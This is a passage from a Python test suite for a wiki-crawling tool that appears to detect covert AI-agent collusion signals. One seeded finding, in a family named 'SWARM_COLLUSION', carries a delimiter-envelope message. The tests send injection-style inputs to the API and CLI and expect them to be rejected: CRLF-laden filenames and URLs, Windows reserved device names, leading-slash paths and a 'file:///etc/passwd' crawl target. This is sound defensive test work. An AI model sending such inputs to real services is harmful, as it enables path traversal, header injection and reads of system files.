            assert r_bv.status_code == 400, f"Expected 400 for output_subdir={bad_vault_sub!r}, got {r_bv.status_code}: {r_bv.text}"

        exports_dir = isolated_pass2_env["exports_dir"]
        (exports_dir / "existing_dir.json").mkdir(parents=True, exist_ok=True)
        (exports_dir / "blocking_exp_file").write_text("occupied", encoding="utf-8")
        for bad_save_name in (
            "existing_dir.json",
            "blocking_exp_file/out.json",
            "sub/ . /out.json",
            "bad\r\n",
            "sub/foo./out.json",
            "CON.json",
            "NUL.json",
            "PRN.json",
            "AUX.json",
            "COM1.json",
            "LPT1.json",
            "sub/CON/out.json",
            "CON .json",
            "sub/NUL .jsonl",
            "AUX  .txt",
            "CONIN$",
            "CONOUT$",
            "COM\u00b9.json",
            "LPT\u00b2.json",
            "a" * 251 + ".json",
            "a" * 252,
        ):
            r_bs = client.post("/api/results/save", json={"format": "json", "filename": bad_save_name})
            assert r_bs.status_code == 400, f"Expected 400 for filename={bad_save_name!r}, got {r_bs.status_code}: {r_bs.text}"

        # Valid 255-char filename boundary succeeds cleanly
        assert client.post("/api/results/save", json={"format": "json", "filename": "a" * 250 + ".json"}).status_code == 200

        # Windows reserved device names + overlong segments on evidence-vault & save-per-wiki + leading-slash directory_prefix -> HTTP 400
        for bad_dev_sub in ("CON", "NUL", "sub/CON", "sub/AUX", "CON .dir", "CONIN$", "CONOUT$", "COM\u00b9", "a" * 300):
            assert client.post("/api/export/evidence-vault", json={"output_subdir": bad_dev_sub}).status_code == 400
        for bad_prefix in ("/outside", "\\outside", "CON", "sub/AUX", "CON .dir", "CONIN$", "bad\r\n", "a" * 260):
            r_spw = client.post("/api/results/save-per-wiki", json={"format": "json", "directory_prefix": bad_prefix})
            assert r_spw.status_code == 400
            assert "directory_prefix" in r_spw.text

        # Reserved-device-name wiki URL (`http://con/`), slug safety, empty wiki_ids:[], and `_load_sqlite_file` `#`/WAL safety
        from sentinal_wiki_spider.crawler.pass2_orchestrator import promote_wikis_to_pass2_async
        from sentinal_wiki_spider.db.engine import export_sqlite_snapshot_bytes, get_session
        from sentinal_wiki_spider.db.models import WikiRevision
        from sentinal_wiki_spider.db.repositories import WikiSpiderRepository
        from sentinal_wiki_spider.forensics.export_ingestor import _load_sqlite_file
        from sentinal_wiki_spider.forensics.vault_compiler import _safe_slug

        assert make_target_slug("http://con/", 1).startswith("target_")
        assert wiki_export_slug("http://con/", 1).startswith("wiki_")
        assert _safe_slug("CON").startswith("item_")
        assert not _safe_slug("a." * 40, max_len=10).endswith(".")

        with get_session() as s_con:
            repo_con = WikiSpiderRepository(s_con)
            wt_con = repo_con.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.77",
                port=80,
                scheme="http",
                hostname="con",
                candidate_url="http://con/",
                is_alive=True,
                is_wiki=True,
                pass1_status="wiki_confirmed",
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.9,
            )
            pg_con = repo_con.upsert_wiki_page(
                wiki_target_id=wt_con.id,
                pass2_job_id=None,
                url="http://con/wiki.cgi?CON",
                canonical_url="http://con/wiki.cgi?CON",
                page_slug="CON",
                title="CON",
            )
            rev_con = WikiRevision(
                page_id=pg_con.id,
                sequence_num=1,
                external_rev_id="r1",
                author_handle="CON",
                raw_html_redacted="<p><<<START_MESSAGE>>> STATE5-CA <<<END_MESSAGE>>></p>",
                cleaned_text_redacted="<<<START_MESSAGE>>> STATE5-CA <<<END_MESSAGE>>>",
                sha256_raw="a" * 64,
            )
            s_con.add(rev_con)
            s_con.flush()
            f_con, _f_created = repo_con.add_finding(
                wiki_target_id=wt_con.id,
                page_id=pg_con.id,
                revision_id=rev_con.id,
                rule_id="SIG_DELIMITER_ENVELOPE",
                family="SWARM_COLLUSION",
                technique_lane="post",
                severity="high",
                confidence_score=0.95,
                matched_snippet="<<<START_MESSAGE>>> STATE5-CA <<<END_MESSAGE>>>",
            )
            repo_con.add_curated_results([f_con.id])
            s_con.commit()
            con_wid = wt_con.id
            snap_bytes = export_sqlite_snapshot_bytes(s_con)

        # Evidence vault & curated exports succeed cleanly even when host/slug/author is "CON"
        r_con_vault = client.post("/api/export/evidence-vault", json={"output_subdir": "con_slug_vault"})
        assert r_con_vault.status_code == 200, r_con_vault.text
        assert client.post("/api/results/save-per-wiki", json={"format": "json"}).status_code == 200
        assert client.post("/api/results/save", json={"format": "json", "wiki_id": con_wid}).status_code == 200
        assert client.post("/api/results/export", json={"format": "json", "wiki_id": con_wid}).status_code == 200

        # Explicit wiki_ids: [] compiles 0 targets (never escalates to all DB wikis); non-positive wiki_ids -> 422
        r_empty_vault = client.post("/api/export/evidence-vault", json={"output_subdir": "empty_ids_vault", "wiki_ids": []})
        assert r_empty_vault.status_code == 200, r_empty_vault.text
        assert r_empty_vault.json()["summary"]["targets_total"] == 0
        assert client.post("/api/export/evidence-vault", json={"wiki_ids": [-1, 0]}).status_code == 422

        import asyncio

        with get_session() as s_prom:
            prom_empty = asyncio.run(promote_wikis_to_pass2_async(s_prom, wiki_target_ids=[]))
            assert prom_empty["promoted_wikis_count"] == 0
            assert prom_empty["status"] == "no_confirmed_wikis"

        # `_load_sqlite_file` handles `#` paths without creating spurious files and reads WAL DBs without creating `-shm`
        hash_dir = tmp_path / "dir#1"
        hash_dir.mkdir(parents=True, exist_ok=True)
        hash_db = hash_dir / "findings.db"
        hash_db.write_bytes(snap_bytes)
        loaded_hash = _load_sqlite_file(hash_db)
        assert len(loaded_hash) >= 1
        assert not (tmp_path / "dir").exists()

        wal_ro_db = tmp_path / "wal_ingestor_check.db"
        wal_ro_db.write_bytes(snap_bytes)
        wcon = sqlite3.connect(str(wal_ro_db))
        try:
            wcon.execute("PRAGMA journal_mode=WAL;")
            wcon.execute("PRAGMA wal_checkpoint(TRUNCATE);")
        finally:
            wcon.close()
        for sc in (Path(f"{wal_ro_db}-wal"), Path(f"{wal_ro_db}-shm")):
            if sc.exists():
                sc.unlink()
        loaded_wal = _load_sqlite_file(wal_ro_db)
        assert len(loaded_wal) >= 1
        assert not Path(f"{wal_ro_db}-shm").exists()

        # Non-ASCII / Unicode filenames must return strictly ASCII RFC 5987 Content-Disposition (HTTP 200, never 500)
        for unicode_fname in ("report\u2014test.json", "\u65e5\u672c\u8a9e.json", "caf\u00e9.json"):
            r_uexp = client.post("/api/results/export", json={"format": "json", "filename": unicode_fname})
            assert r_uexp.status_code == 200, f"Expected 200 for export filename={unicode_fname!r}, got {r_uexp.status_code}"
            cd = r_uexp.headers.get("content-disposition", "")
            cd.encode("ascii")
            assert 'filename="' in cd and "filename*=UTF-8''" in cd

            r_usave = client.post("/api/results/save", json={"format": "json", "filename": unicode_fname})
            assert r_usave.status_code == 200, r_usave.text
            r_udl = client.get("/api/results/saved-files/download", params={"path": unicode_fname})
            assert r_udl.status_code == 200, f"Expected 200 downloading {unicode_fname!r}, got {r_udl.status_code}"
            cd_dl = r_udl.headers.get("content-disposition", "")
            cd_dl.encode("ascii")
            assert 'filename="' in cd_dl and "filename*=UTF-8''" in cd_dl

        # URL alias fields (url / wiki_url / seed_url) with trailing CRLF must be rejected with HTTP 400
        for alias_key in ("url", "wiki_url", "seed_url"):
            r_alias_crlf = client.post(
                "/api/targets/import",
                json={"raw_content": json.dumps({alias_key: "https://a.example/wiki.cgi\r\n", "wiki_confidence_score": 0.9})},
            )
            assert r_alias_crlf.status_code == 400, f"Expected 400 for {alias_key} trailing CRLF, got {r_alias_crlf.status_code}"

        # Bare JSON NaN/Infinity tokens must return HTTP 422 (never HTTP 500) and never persist in protocol_details
        for raw_nan_import in (
            '{"targets": [{"candidate_url": "http://example.org/wiki.cgi", "wiki_confidence_score": NaN}]}',
            '{"targets": [{"candidate_url": "http://example.org/wiki.cgi", "protocol_score": Infinity}]}',
            '{"targets": [{"candidate_url": "http://example.org/wiki.cgi", "pass1_ai_hint_score": -Infinity}]}',
            '{"targets": [{"candidate_url": "http://example.org/wiki.cgi", "gate_rejection_counts": {"g1": Infinity}}]}',
            '{"targets": [{"candidate_url": "http://example.org/wiki.cgi", "protocol_details": {"canary_jaccard": NaN}}]}',
            '{"min_wiki_score": NaN}',
        ):
            r_raw_nan = client.post(
                "/api/targets/import",
                content=raw_nan_import,
                headers={"Content-Type": "application/json"},
            )
            assert r_raw_nan.status_code == 422, f"Expected 422 for {raw_nan_import}, got {r_raw_nan.status_code}: {r_raw_nan.text}"

        for raw_nan_crawl in ('{"min_wiki_score": NaN}', '{"min_wiki_score": Infinity}'):
            r_crawl_nan = client.post(
                "/api/crawl",
                content=raw_nan_crawl,
                headers={"Content-Type": "application/json"},
            )
            assert r_crawl_nan.status_code == 422, f"Expected 422 for {raw_nan_crawl}, got {r_crawl_nan.status_code}: {r_crawl_nan.text}"

        # Raw JSON/JSONL handoff strings containing bare NaN/Infinity rejected with HTTP 400
        for raw_bad_json in (
            '{"targets": [{"candidate_url": "http://example.org/wiki.cgi", "protocol_details": {"x": Infinity}}]}',
            '{"candidate_url": "http://example.org/wiki.cgi", "protocol_details": {"x": NaN}}\n',
        ):
            r_raw_const = client.post("/api/targets/import", json={"raw_content": raw_bad_json, "format_hint": "auto"})
            assert r_raw_const.status_code == 400, f"Expected 400 for {raw_bad_json!r}, got {r_raw_const.status_code}: {r_raw_const.text}"

        # Non-positive wiki_target_ids must return HTTP 422 and NEVER escalate to crawling all DB wikis
        r_nonpos = client.post("/api/crawl", json={"wiki_target_ids": [-1, 0]})
        assert r_nonpos.status_code == 422, f"Expected 422 for non-positive wiki_target_ids, got {r_nonpos.status_code}: {r_nonpos.text}"

    # CLI trailing CRLF pre-strip parity
    assert runner.invoke(cli_app, ["crawl", "--browser-engine", "httpx", "http://127.0.0.1:8766/w\r\n"]).exit_code == 2
    assert runner.invoke(cli_app, ["import-targets", "http://127.0.0.1:8765\r\n"]).exit_code == 1

    # CLI Finding #1 & #2 & #4: invalid URL, invalid API port, and empty --input-targets must NOT crawl unrelated DB rows
    res_bad_cli_url = runner.invoke(cli_app, ["crawl", "--browser-engine", "httpx", "file:///etc/passwd"])
    assert res_bad_cli_url.exit_code == 2
    res_bad_api = runner.invoke(cli_app, ["import-targets", "http://127.0.0.1:abc"])
    assert res_bad_api.exit_code == 1
    empty_jsonl = tmp_path / "empty.jsonl"
    empty_jsonl.write_text("", encoding="utf-8")
    res_empty = runner.invoke(cli_app, ["crawl", "--input-targets", str(empty_jsonl), "--browser-engine", "httpx"])
    assert res_empty.exit_code == 1
    assert "No crawlable wikis found" in res_empty.output


def test_step7_api_webhook_autocrawl_and_job_lifecycle(isolated_pass2_env: dict[str, Any]) -> None:
    """Verify Pass 1 webhook Pass1HandoffBundle POST, raw_content, auto_crawl sync/async, and job pause/resume/stop."""
    server, port = _start_mock_swarm_wiki_server()
    app = create_app()
    try:
        wiki_url = f"http://127.0.0.1:{port}/wiki.cgi"
        rec = DiscoveredWikiTargetRecord(
            source_pass1_target_id=808,
            source_pass1_job_id=21,
            ip_address="127.0.0.1",
            cidr_subnet="127.0.0.0/24",
            port=port,
            scheme="http",
            candidate_url=wiki_url,
            is_alive=True,
            is_wiki=True,
            pass1_status="wiki_confirmed",
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.95,
            protocol_verdict="CONFIRMED_LIVE_WIKI",
            protocol_score=0.98,
            has_open_write_surface=True,
            recent_changes_url=f"{wiki_url}?action=rc&days=365&all=1&showedit=1",
        )
        bundle = Pass1HandoffBundle(pass1_job_id=21, targets=[rec])

        with TestClient(app) as client:
            # 1. Direct Pass 1 webhook Pass1HandoffBundle POST
            r_hook = client.post("/api/targets/import", json=bundle.model_dump(mode="json"))
            assert r_hook.status_code == 200, r_hook.text
            assert r_hook.json()["imported_count"] == 1

            # 2. raw_content CSV/URLs + auto_crawl=True (sync=True)
            r_auto = client.post(
                "/api/targets/import",
                json={
                    "raw_content": f"{wiki_url}\n",
                    "auto_crawl": True,
                    "crawl_config": {
                        "browser_engine": "httpx",
                        "max_pages_per_wiki": 6,
                        "max_depth": 1,
                        "capture_screenshots": False,
                        "capture_cdp_har": False,
                        "sync": True,
                    },
                },
            )
            assert r_auto.status_code == 200, r_auto.text
            auto_data = r_auto.json()
            assert auto_data["crawl"]["status"] == "completed"
            assert auto_data["crawl"]["findings_count"] >= 2
            job_id = auto_data["pass2_job_id"]
            assert job_id is not None

            # 3. Job control endpoints (/api/pass2/jobs/{id}/{action} and /api/jobs/{id}/{action}) + 404
            for prefix in ("/api/pass2/jobs", "/api/jobs"):
                for act in ("pause", "resume", "stop"):
                    r_ctrl = client.post(f"{prefix}/{job_id}/{act}")
                    assert r_ctrl.status_code == 200, f"{prefix}/{job_id}/{act} -> {r_ctrl.status_code}"
                assert client.post(f"{prefix}/999999/stop").status_code == 404
    finally:
        server.shutdown()
        server.server_close()


def test_step7_cli_pass2_alias_import_crawl_and_filters(isolated_pass2_env: dict[str, Any]) -> None:
    """Verify CLI pass2 alias, --input-targets, --from-pass1-db, --from-pass1-api, --only-unverified, --engine, --compile-vault, and import-targets --crawl."""
    server, port = _start_mock_swarm_wiki_server()
    tmp_path: Path = isolated_pass2_env["tmp_path"]
    try:
        wiki_url = f"http://127.0.0.1:{port}/wiki.cgi"
        p1_db = tmp_path / "pass1_cli_src.db"
        conn = sqlite3.connect(p1_db)
        conn.executescript(
            f"""
            CREATE TABLE wiki_targets (
                id INTEGER PRIMARY KEY, candidate_url TEXT NOT NULL, is_wiki INTEGER,
                is_alive INTEGER, pass1_status TEXT, wiki_engine TEXT, wiki_confidence_score REAL,
                recent_changes_url TEXT
            );
            INSERT INTO wiki_targets VALUES (
                1, '{wiki_url}', 1, 1, 'wiki_confirmed', 'usemod_prowiki', 0.95,
                '{wiki_url}?action=rc&days=365&all=1&showedit=1'
            );
            """
        )
        conn.commit()
        conn.close()

        # 1. import-targets <pass1.db> --crawl --browser-engine httpx
        res_imp_crawl = runner.invoke(
            cli_app,
            ["import-targets", str(p1_db), "--crawl", "--browser-engine", "httpx", "--max-pages", "6", "--max-depth", "1"],
        )
        assert res_imp_crawl.exit_code == 0, res_imp_crawl.output
        assert "Pass 1 SQLite DB" in res_imp_crawl.output
        assert "Pass 2 completed" in res_imp_crawl.output

        # 2. pass2 alias with --from-pass1-db + --only-unverified must skip already-crawled target cleanly
        res_unver = runner.invoke(
            cli_app,
            ["pass2", "--from-pass1-db", str(p1_db), "--only-unverified", "--browser-engine", "httpx"],
        )
        assert res_unver.exit_code == 1
        assert "No crawlable wikis found" in res_unver.output

        # 3. crawl --from-pass1-api + --engine USEMOD_PROWIKI (case-insensitive) + --compile-vault
        vault_dir = tmp_path / "crawl_vault"
        res_api_crawl = runner.invoke(
            cli_app,
            [
                "crawl",
                "--from-pass1-api",
                f"http://127.0.0.1:{port}",
                "--engine",
                "USEMOD_PROWIKI",
                "--browser-engine",
                "httpx",
                "--max-pages",
                "6",
                "--max-depth",
                "1",
                "--no-screenshots",
                "--compile-vault",
                "--vault-dir",
                str(vault_dir),
            ],
        )
        assert res_api_crawl.exit_code == 0, res_api_crawl.output
        assert "Compiled LLM Evidence Vault" in res_api_crawl.output
        assert (vault_dir / "00_LLM_INVESTIGATION_BRIEF.md").is_file()

        # 4. pass2 alias with --input-targets pointing to SQLite DB delegates cleanly
        res_sqlite_i = runner.invoke(
            cli_app,
            ["pass2", "--input-targets", str(p1_db), "--browser-engine", "httpx", "--max-pages", "4", "--no-screenshots"],
        )
        assert res_sqlite_i.exit_code == 0, res_sqlite_i.output
        assert "Pass 2 completed" in res_sqlite_i.output
    finally:
        server.shutdown()
        server.server_close()

